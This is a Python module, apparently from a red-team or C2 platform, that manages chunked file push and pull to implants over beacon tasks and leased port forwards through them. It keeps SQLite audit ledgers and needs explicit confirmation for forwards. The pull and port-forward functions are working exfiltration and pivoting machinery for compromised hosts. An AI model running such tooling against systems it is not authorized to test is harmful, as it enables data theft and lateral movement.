"""C2 文件分块传输与端口转发租约：复用现有植入体审批与加密 beacon 任务通道。

- 文件传输：push（平台→植入体，分块入队 beacon 任务）与 pull（植入体→平台，分块上报后按
  sha256 校验重组），全部落 SQLite 台账便于审计；
- 端口转发：创建需显式 confirm 确认，绑定 TTL 租约；到期可由 sweep 自动停止并下发停止任务。
"""
from __future__ import annotations
from app.db.gateway import get_sync_connection as _gateway_connect

import base64
import hashlib
import re
import sqlite3
import uuid
from datetime import datetime, timedelta, timezone
from typing import Any

from app.tools import c2_protocol

_LOCK_TABLE_SQL = """
CREATE TABLE IF NOT EXISTS c2_file_transfers (
    id TEXT PRIMARY KEY,
    implant_id TEXT NOT NULL DEFAULT '',
    direction TEXT NOT NULL DEFAULT 'push',
    filename TEXT NOT NULL DEFAULT '',
    total_chunks INTEGER NOT NULL DEFAULT 0,
    chunk_size INTEGER NOT NULL DEFAULT 0,
    size_bytes INTEGER NOT NULL DEFAULT 0,
    sha256 TEXT NOT NULL DEFAULT '',
    status TEXT NOT NULL DEFAULT 'pending',
    task_ids TEXT NOT NULL DEFAULT '[]',
    created_at TEXT NOT NULL DEFAULT '',
    updated_at TEXT NOT NULL DEFAULT ''
);
CREATE TABLE IF NOT EXISTS c2_file_chunks (
    transfer_id TEXT NOT NULL,
    idx INTEGER NOT NULL,
    data_b64 TEXT NOT NULL DEFAULT '',
    received_at TEXT NOT NULL DEFAULT '',
    PRIMARY KEY (transfer_id, idx)
);
CREATE TABLE IF NOT EXISTS c2_port_forwards (
    id TEXT PRIMARY KEY,
    implant_id TEXT NOT NULL DEFAULT '',
    listen_port INTEGER NOT NULL DEFAULT 0,
    remote_host TEXT NOT NULL DEFAULT '',
    remote_port INTEGER NOT NULL DEFAULT 0,
    ttl_seconds INTEGER NOT NULL DEFAULT 0,
    expires_at TEXT NOT NULL DEFAULT '',
    status TEXT NOT NULL DEFAULT 'active',
    start_task_id TEXT NOT NULL DEFAULT '',
    stop_task_id TEXT NOT NULL DEFAULT '',
    created_at TEXT NOT NULL DEFAULT '',
    updated_at TEXT NOT NULL DEFAULT ''
);
"""
_HOST_RE = re.compile(r"^[A-Za-z0-9_.:\[\]-]{1,253}$")


def _now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def _db_path(db_path: str | None = None) -> str:
    if db_path:
        return str(db_path)
    try:
        from app.fusion import traffic_ledger

        p = str(getattr(traffic_ledger, "DB_PATH", "") or "")
        if p:
            return p
    except Exception:
        pass
    try:
        from app.db import session as _session

        return str(getattr(_session, "DB_PATH", "") or "")
    except Exception:
        return ""


def _conn(db_path: str | None = None) -> sqlite3.Connection | None:
    path = _db_path(db_path)
    if not path:
        return None
    try:
        conn = _gateway_connect(path, timeout=6.0)
        conn.row_factory = sqlite3.Row
        conn.executescript(_LOCK_TABLE_SQL)
        return conn
    except Exception:
        return None


def chunk_bytes(data: bytes, chunk_size: int = 4096) -> list[str]:
    size = max(64, min(int(chunk_size or 4096), 256 * 1024))
    return [base64.b64encode(data[i : i + size]).decode("ascii") for i in range(0, len(data), size)] or [""]


def reassemble_chunks(chunks: list[str] | dict[int, str], *, expected_sha256: str = "", max_bytes: int = 16 * 1024 * 1024) -> dict[str, Any]:
    """按序号重组分块并校验 sha256；缺块或篡改返回 ok=False。"""
    if isinstance(chunks, dict):
        items = chunks
    else:
        items = {i: c for i, c in enumerate(chunks or [])}
    if not items:
        return {"ok": False, "error": "没有分块数据"}
    total = 0
    out = bytearray()
    try:
        for idx in sorted(int(k) for k in items):
            raw = base64.b64decode(str(items[idx] if idx in items else items[str(idx)]) or "", validate=False)
            total += len(raw)
            if total > max_bytes:
                return {"ok": False, "error": "重组内容超过大小上限"}
            out.extend(raw)
    except Exception as exc:  # noqa: BLE001
        return {"ok": False, "error": f"分块解码失败：{type(exc).__name__}"}
    digest = hashlib.sha256(out).hexdigest()
    if expected_sha256 and digest != expected_sha256.lower():
        return {"ok": False, "error": "sha256 校验不一致（分块缺失或被篡改）", "sha256": digest}
    return {"ok": True, "data": bytes(out), "size": len(out), "sha256": digest}


def _task_ids(raw: Any) -> list[str]:
    import json

    try:
        v = json.loads(str(raw or "[]"))
        return [str(x) for x in v] if isinstance(v, list) else []
    except Exception:
        return []


def _transfer_dto(row: sqlite3.Row) -> dict[str, Any]:
    return {
        "id": row["id"], "implant_id": row["implant_id"], "direction": row["direction"],
        "filename": row["filename"], "total_chunks": int(row["total_chunks"] or 0),
        "chunk_size": int(row["chunk_size"] or 0), "size_bytes": int(row["size_bytes"] or 0),
        "sha256": row["sha256"] or "", "status": row["status"] or "",
        "task_ids": _task_ids(row["task_ids"]), "created_at": row["created_at"] or "",
        "updated_at": row["updated_at"] or "",
    }


def push_file(
    implant_id: str,
    filename: str,
    data_b64: str = "",
    *,
    chunk_size: int = 4096,
    db_path: str | None = None,
) -> dict[str, Any]:
    """将文件分块推送到植入体（写入待拉取 beacon 任务；未审批植入体拉取为空）。"""
    if c2_protocol._load_row(implant_id, db_path) is None:
        return {"ok": False, "error": "植入体不存在"}
    fname = re.sub(r"[^A-Za-z0-9_.-]", "_", str(filename or "file.bin").strip())[:120] or "file.bin"
    try:
        raw = base64.b64decode(str(data_b64 or ""), validate=False) if data_b64 else b""
    except Exception:
        return {"ok": False, "error": "data_b64 不是合法 base64"}
    if len(raw) > 8 * 1024 * 1024:
        return {"ok": False, "error": "文件过大（上限 8MB）"}
    chunks = chunk_bytes(raw, chunk_size)
    sha = hashlib.sha256(raw).hexdigest()
    tid = uuid.uuid4().hex[:12]
    task_ids: list[str] = []
    for idx, ch in enumerate(chunks):
        cmd = f"file_push|{tid}|{fname}|{idx}|{len(chunks)}|{sha}|{ch}"
        res = c2_protocol.enqueue_beacon_task(implant_id, cmd, db_path=db_path)
        if res.get("ok"):
            task_ids.append(str(res.get("task_id") or ""))
    conn = _conn(db_path)
    if conn is None:
        return {"ok": False, "error": "数据库不可用"}
    now = _now_iso()
    try:
        conn.execute(
            "INSERT INTO c2_file_transfers (id, implant_id, direction, filename, total_chunks, chunk_size,"
            " size_bytes, sha256, status, task_ids, created_at, updated_at)"
            " VALUES (?, ?, 'push', ?, ?, ?, ?, ?, ?, ?, ?, ?)",
            (tid, implant_id, fname, len(chunks), max(64, min(int(chunk_size or 4096), 256 * 1024)),
             len(raw), sha, "queued" if task_ids else "failed", str(task_ids), now, now),
        )
        conn.commit()
        return {
            "ok": bool(task_ids), "transfer_id": tid, "filename": fname, "total_chunks": len(chunks),
            "size_bytes": len(raw), "sha256": sha, "task_ids": task_ids, "status": "queued",
        }
    finally:
        conn.close()


def request_pull(
    implant_id: str,
    filename: str,
    *,
    chunk_size: int = 4096,
    expected_sha256: str = "",
    expected_size: int = 0,
    db_path: str | None = None,
) -> dict[str, Any]:
    """请求植入体回传文件：建 pull 台账并入队抓取任务，后续通过 submit_chunk 分块上报。"""
    if c2_protocol._load_row(implant_id, db_path) is None:
        return {"ok": False, "error": "植入体不存在"}
    fname = re.sub(r"[^A-Za-z0-9_.-]", "_", str(filename or "file.bin").strip())[:120] or "file.bin"
    size = max(64, min(int(chunk_size or 4096), 256 * 1024))
    tid = uuid.uuid4().hex[:12]
    cmd = f"file_pull_request|{tid}|{fname}|{size}|{str(expected_sha256 or '')[:64]}"
    task = c2_protocol.enqueue_beacon_task(implant_id, cmd, db_path=db_path)
    conn = _conn(db_path)
    if conn is None:
        return {"ok": False, "error": "数据库不可用"}
    now = _now_iso()
    try:
        conn.execute(
            "INSERT INTO c2_file_transfers (id, implant_id, direction, filename, total_chunks, chunk_size,"
            " size_bytes, sha256, status, task_ids, created_at, updated_at)"
            " VALUES (?, ?, 'pull', ?, 0, ?, ?, ?, 'waiting_chunks', ?, ?, ?)",
            (tid, implant_id, fname, size, max(0, int(expected_size or 0)), str(expected_sha256 or "").lower()[:64],
             str([task.get("task_id")] if task.get("task_id") else []), now, now),
        )
        conn.commit()
        return {
            "ok": bool(task.get("ok")), "transfer_id": tid, "filename": fname, "chunk_size": size,
            "task_id": task.get("task_id", ""), "status": "waiting_chunks",
        }
    finally:
        conn.close()


def submit_chunk(
    transfer_id: str,
    index: int,
    data_b64: str,
    *,
    total_chunks: int | None = None,
    db_path: str | None = None,
) -> dict[str, Any]:
    """植入体分块上报 pull 文件；收齐自动按 sha256 校验并标记 done/failed。"""
    conn = _conn(db_path)
    if conn is None:
        return {"ok": False, "error": "数据库不可用"}
    now = _now_iso()
    try:
        row = conn.execute("SELECT * FROM c2_file_transfers WHERE id = ?", (transfer_id,)).fetchone()
        if row is None:
            return {"ok": False, "error": "传输任务不存在"}
        if row["direction"] != "pull":
            return {"ok": False, "error": "仅 pull 传输接受分块上报"}
        try:
            idx = int(index)
        except (TypeError, ValueError):
            return {"ok": False, "error": "index 必须为整数"}
        if idx < 0 or idx > 100000:
            return {"ok": False, "error": "index 越界"}
        raw = base64.b64decode(str(data_b64 or ""), validate=False)
        conn.execute(
            "INSERT OR REPLACE INTO c2_file_chunks (transfer_id, idx, data_b64, received_at) VALUES (?, ?, ?, ?)",
            (transfer_id, idx, base64.b64encode(raw).decode("ascii"), now),
        )
        tc = int(total_chunks or 0) or int(row["total_chunks"] or 0)
        if tc > 0:
            conn.execute(
                "UPDATE c2_file_transfers SET total_chunks = ?, updated_at = ? WHERE id = ?",
                (tc, now, transfer_id),
            )
        rows = conn.execute(
            "SELECT idx, data_b64 FROM c2_file_chunks WHERE transfer_id = ? ORDER BY idx ASC", (transfer_id,)
        ).fetchall()
        total = int(tc or len(rows))
        if total > 0 and len(rows) >= total:
            chunks_map = {int(r["idx"]): r["data_b64"] for r in rows}
            # 按声明的总数检查是否有缺失序号
            missing_idx = [i for i in range(total) if i not in chunks_map]
            if not missing_idx:
                reas = reassemble_chunks(chunks_map, expected_sha256=str(row["sha256"] or ""))
                status = "done" if reas.get("ok") else "failed"
                conn.execute(
                    "UPDATE c2_file_transfers SET status = ?, size_bytes = ?, sha256 = ?, updated_at = ? WHERE id = ?",
                    (status, int(reas.get("size") or 0), str(reas.get("sha256") or row["sha256"] or ""), now, transfer_id),
                )
                conn.commit()
                out = {"ok": bool(reas.get("ok")), "transfer_id": transfer_id, "status": status, "received_chunks": len(rows), "error": reas.get("error", "")}
                if reas.get("data") is not None:
                    out["data_b64"] = base64.b64encode(reas["data"]).decode("ascii")
                    out["sha256"] = reas.get("sha256", "")
                    out["size_bytes"] = reas.get("size", 0)
                return out
        conn.execute("UPDATE c2_file_transfers SET updated_at = ? WHERE id = ?", (now, transfer_id))
        conn.commit()
        return {"ok": True, "transfer_id": transfer_id, "status": "waiting_chunks", "received_chunks": len(rows), "total_chunks": total}
    finally:
        conn.close()


def list_transfers(implant_id: str = "", *, db_path: str | None = None, limit: int = 30) -> list[dict[str, Any]]:
    conn = _conn(db_path)
    if conn is None:
        return []
    try:
        if implant_id:
            rows = conn.execute(
                "SELECT * FROM c2_file_transfers WHERE implant_id = ? ORDER BY created_at DESC LIMIT ?",
                (implant_id, max(1, min(int(limit or 30), 100))),
            ).fetchall()
        else:
            rows = conn.execute(
                "SELECT * FROM c2_file_transfers ORDER BY created_at DESC LIMIT ?",
                (max(1, min(int(limit or 30), 100)),),
            ).fetchall()
        return [_transfer_dto(r) for r in rows]
    finally:
        conn.close()


def get_transfer(transfer_id: str, *, db_path: str | None = None) -> dict[str, Any] | None:
    conn = _conn(db_path)
    if conn is None:
        return None
    try:
        row = conn.execute("SELECT * FROM c2_file_transfers WHERE id = ?", (transfer_id,)).fetchone()
        if row is None:
            return None
        dto = _transfer_dto(row)
        chunk_rows = conn.execute(
            "SELECT idx, data_b64 FROM c2_file_chunks WHERE transfer_id = ? ORDER BY idx ASC", (transfer_id,)
        ).fetchall()
        dto["received_chunks"] = len(chunk_rows)
        if chunk_rows and dto["status"] == "done":
            reas = reassemble_chunks({int(r["idx"]): r["data_b64"] for r in chunk_rows}, expected_sha256=dto["sha256"])
            if reas.get("ok"):
                dto["data_b64"] = base64.b64encode(reas["data"]).decode("ascii")
        return dto
    finally:
        conn.close()


def create_port_forward(
    implant_id: str,
    remote_host: str,
    remote_port: int,
    *,
    listen_port: int = 0,
    ttl_seconds: int = 1800,
    confirm: bool = False,
    db_path: str | None = None,
) -> dict[str, Any]:
    """创建端口转发租约：必须 confirm=True；TTL 到期由 sweep 自动下发停止。"""
    if not confirm:
        return {"ok": False, "approval_required": True, "error": "创建端口转发属于能力边界变更，必须显式 confirm=true"}
    if c2_protocol._load_row(implant_id, db_path) is None:
        return {"ok": False, "error": "植入体不存在"}
    host = str(remote_host or "").strip()
    if not host or not _HOST_RE.match(host):
        return {"ok": False, "error": "remote_host 非法"}
    try:
        rp = int(remote_port)
        lp = int(listen_port or 0)
        ttl = max(60, min(int(ttl_seconds or 1800), 86400))
    except (TypeError, ValueError):
        return {"ok": False, "error": "端口/TTL 必须为整数"}
    if not (1 <= rp <= 65535) or not (0 <= lp <= 65535):
        return {"ok": False, "error": "端口超出范围"}
    fid = uuid.uuid4().hex[:12]
    now_dt = datetime.now(timezone.utc)
    expires_at = (now_dt + timedelta(seconds=ttl)).isoformat()
    cmd = f"portfwd_start|{fid}|{lp}|{host}|{rp}|{ttl}"
    task = c2_protocol.enqueue_beacon_task(implant_id, cmd, db_path=db_path)
    conn = _conn(db_path)
    if conn is None:
        return {"ok": False, "error": "数据库不可用"}
    try:
        conn.execute(
            "INSERT INTO c2_port_forwards (id, implant_id, listen_port, remote_host, remote_port, ttl_seconds,"
            " expires_at, status, start_task_id, stop_task_id, created_at, updated_at)"
            " VALUES (?, ?, ?, ?, ?, ?, ?, 'active', ?, '', ?, ?)",
            (fid, implant_id, lp, host, rp, ttl, expires_at, str(task.get("task_id") or ""), now_dt.isoformat(), now_dt.isoformat()),
        )
        conn.commit()
        return {
            "ok": bool(task.get("ok")), "forward_id": fid, "implant_id": implant_id,
            "listen_port": lp, "remote_host": host, "remote_port": rp,
            "ttl_seconds": ttl, "expires_at": expires_at, "task_id": task.get("task_id", ""), "status": "active",
        }
    finally:
        conn.close()


def stop_port_forward(forward_id: str, *, reason: str = "manual", db_path: str | None = None) -> dict[str, Any]:
    conn = _conn(db_path)
    if conn is None:
        return {"ok": False, "error": "数据库不可用"}
    now = _now_iso()
    try:
        row = conn.execute("SELECT * FROM c2_port_forwards WHERE id = ?", (forward_id,)).fetchone()
        if row is None:
            return {"ok": False, "error": "转发租约不存在"}
        if row["status"] != "active":
            return {"ok": True, "forward_id": forward_id, "status": row["status"], "already_stopped": True}
        cmd = f"portfwd_stop|{forward_id}|{reason}"
        task = c2_protocol.enqueue_beacon_task(str(row["implant_id"]), cmd, db_path=db_path)
        conn.execute(
            "UPDATE c2_port_forwards SET status = 'stopped', stop_task_id = ?, updated_at = ? WHERE id = ?",
            (str(task.get("task_id") or ""), now, forward_id),
        )
        conn.commit()
        return {"ok": True, "forward_id": forward_id, "status": "stopped", "stop_task_id": str(task.get("task_id") or "")}
    finally:
        conn.close()


def list_port_forwards(implant_id: str = "", *, db_path: str | None = None) -> list[dict[str, Any]]:
    conn = _conn(db_path)
    if conn is None:
        return []
    try:
        now = datetime.now(timezone.utc)
        if implant_id:
            rows = conn.execute(
                "SELECT * FROM c2_port_forwards WHERE implant_id = ? ORDER BY created_at DESC LIMIT 100", (implant_id,)
            ).fetchall()
        else:
            rows = conn.execute("SELECT * FROM c2_port_forwards ORDER BY created_at DESC LIMIT 100").fetchall()
        out = []
        for r in rows:
            remaining = 0
            if r["status"] == "active" and r["expires_at"]:
                try:
                    remaining = max(0, int((datetime.fromisoformat(str(r["expires_at"])).replace(tzinfo=timezone.utc) - now).total_seconds()))
                except Exception:
                    remaining = 0
            out.append({
                "id": r["id"], "implant_id": r["implant_id"], "listen_port": int(r["listen_port"] or 0),
                "remote_host": r["remote_host"], "remote_port": int(r["remote_port"] or 0),
                "ttl_seconds": int(r["ttl_seconds"] or 0), "expires_at": r["expires_at"] or "",
                "status": r["status"] or "", "remaining_seconds": remaining,
                "start_task_id": r["start_task_id"] or "", "stop_task_id": r["stop_task_id"] or "",
                "created_at": r["created_at"] or "", "updated_at": r["updated_at"] or "",
            })
        return out
    finally:
        conn.close()


def sweep_expired_forwards(*, db_path: str | None = None, now: datetime | None = None) -> dict[str, Any]:
    cur = now or datetime.now(timezone.utc)
    conn = _conn(db_path)
    if conn is None:
        return {"ok": False, "error": "数据库不可用", "stopped": 0, "forward_ids": []}
    try:
        rows = conn.execute("SELECT id, expires_at FROM c2_port_forwards WHERE status = 'active'").fetchall()
        expired: list[str] = []
        for r in rows:
            try:
                exp = datetime.fromisoformat(str(r["expires_at"]).replace("Z", "+00:00"))
                if exp.tzinfo is None:
                    exp = exp.replace(tzinfo=timezone.utc)
            except Exception:
                continue
            if exp <= cur:
                expired.append(str(r["id"]))
        stopped: list[str] = []
        for fid in expired:
            res = stop_port_forward(fid, reason="ttl_expired", db_path=db_path)
            if res.get("ok"):
                stopped.append(fid)
        return {"ok": True, "stopped": len(stopped), "forward_ids": stopped}
    finally:
        conn.close()
